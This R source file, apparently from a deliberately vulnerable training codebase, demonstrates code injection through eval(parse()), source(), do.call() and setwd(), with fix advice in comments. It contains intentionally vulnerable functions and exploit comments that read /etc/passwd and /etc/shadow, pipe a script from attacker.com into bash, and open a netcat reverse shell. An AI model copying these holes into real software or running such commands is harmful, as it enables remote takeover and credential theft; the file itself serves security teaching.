# =============================================================================
# FILE: 01_injection/code_injection.R
#
# VULNERABILITY CATEGORY: Code Injection / Arbitrary Code Execution (CWE-94)
# OWASP TOP 10: A03:2021 - Injection
#
# DESCRIPTION:
#   R's meta-programming facilities — eval(), parse(), source(), and do.call()
#   — can evaluate arbitrary R expressions at runtime. When user-controlled
#   data flows into these functions without sanitization, an attacker can
#   execute arbitrary R code within the process, which typically leads to:
#     - Reading/writing arbitrary files
#     - Spawning OS processes (via system())
#     - Exfiltrating data
#     - Installing malicious packages
#
#   This is one of the most critical vulnerability classes in R because the
#   language is designed around dynamic code execution.
#
# VULNERABILITIES IN THIS FILE:
#   VULN-12: Code Injection via eval(parse(text = user_input))
#   VULN-13: Code Injection via source() on a user-controlled file path
#   VULN-14: Code Injection via do.call() with user-controlled function name
#   VULN-15: Code Injection via setwd() + source() on user-controlled path
#
# REFERENCES:
#   https://cwe.mitre.org/data/definitions/94.html
#   https://owasp.org/www-community/attacks/Code_Injection
# =============================================================================


# -----------------------------------------------------------------------------
# VULN-12: Code Injection via eval(parse(text = user_input))
#
# eval(parse(text=...)) is the R equivalent of JavaScript's eval(). Any string
# passed as user_input will be parsed and executed as R code.
# An attacker can supply: expression = "system('cat /etc/passwd')"
# FIX: Never eval user-supplied strings. Use a safe expression parser or
#      restrict to a predefined set of allowed operations.
# -----------------------------------------------------------------------------
calculate_expression <- function(expression) {
  # VULNERABLE: arbitrary user expression is evaluated
  result <- eval(parse(text = expression))
  result
}

# Exploit: calculate_expression("system('id', intern=TRUE)")
# Exploit: calculate_expression("readLines('/etc/passwd')")


# -----------------------------------------------------------------------------
# VULN-13: Code Injection via source() on a user-controlled file path
#
# source() executes an R script file. If the path is user-controlled, an
# attacker can point it to a malicious script (e.g., on a network share
# or an uploaded file they control).
# FIX: Validate the path against an allowlist of safe script directories.
# -----------------------------------------------------------------------------
load_plugin <- function(plugin_name) {
  # VULNERABLE: plugin_name is used directly to construct a source() call
  plugin_path <- paste0("plugins/", plugin_name, ".R")
  source(plugin_path)
}

# Exploit: load_plugin("../../../../tmp/malicious")
# Exploit (path traversal + code injection): load_plugin("../../../etc/cron.d/evil")


# -----------------------------------------------------------------------------
# VULN-14: Code Injection via do.call() with user-controlled function name
#
# do.call() calls a named function. If the function name comes from user input
# it allows an attacker to invoke any R function, including dangerous ones.
# An attacker can supply: func_name = "system", args = list("id")
# FIX: Validate func_name against a strict allowlist of safe functions.
# -----------------------------------------------------------------------------
apply_transformation <- function(func_name, data) {
  # VULNERABLE: func_name from user input is called via do.call
  result <- do.call(func_name, list(data))
  result
}

# Exploit: apply_transformation("system", list("curl http://attacker.com/shell.sh | bash"))
# Exploit: apply_transformation("readLines", list("/etc/shadow"))


# -----------------------------------------------------------------------------
# VULN-15: Code Injection via setwd() + source() with user-controlled directory
#
# Changing the working directory to a user-controlled path and then sourcing
# a fixed-name script allows an attacker to plant a malicious "init.R" in a
# directory they control (e.g., via a file upload vulnerability).
# FIX: Never change working directory based on user input. Use absolute,
#      validated paths.
# -----------------------------------------------------------------------------
initialize_project <- function(project_dir) {
  # VULNERABLE: setwd to user-controlled directory, then source a local file
  old_wd <- getwd()
  on.exit(setwd(old_wd))

  setwd(project_dir)       # VULN: user controls the directory
  source("init.R")         # VULN: now sources attacker-controlled init.R
}

# Exploit: initialize_project("/tmp/attacker_upload/")
# where /tmp/attacker_upload/init.R contains: system("nc attacker.com 4444 -e /bin/bash")
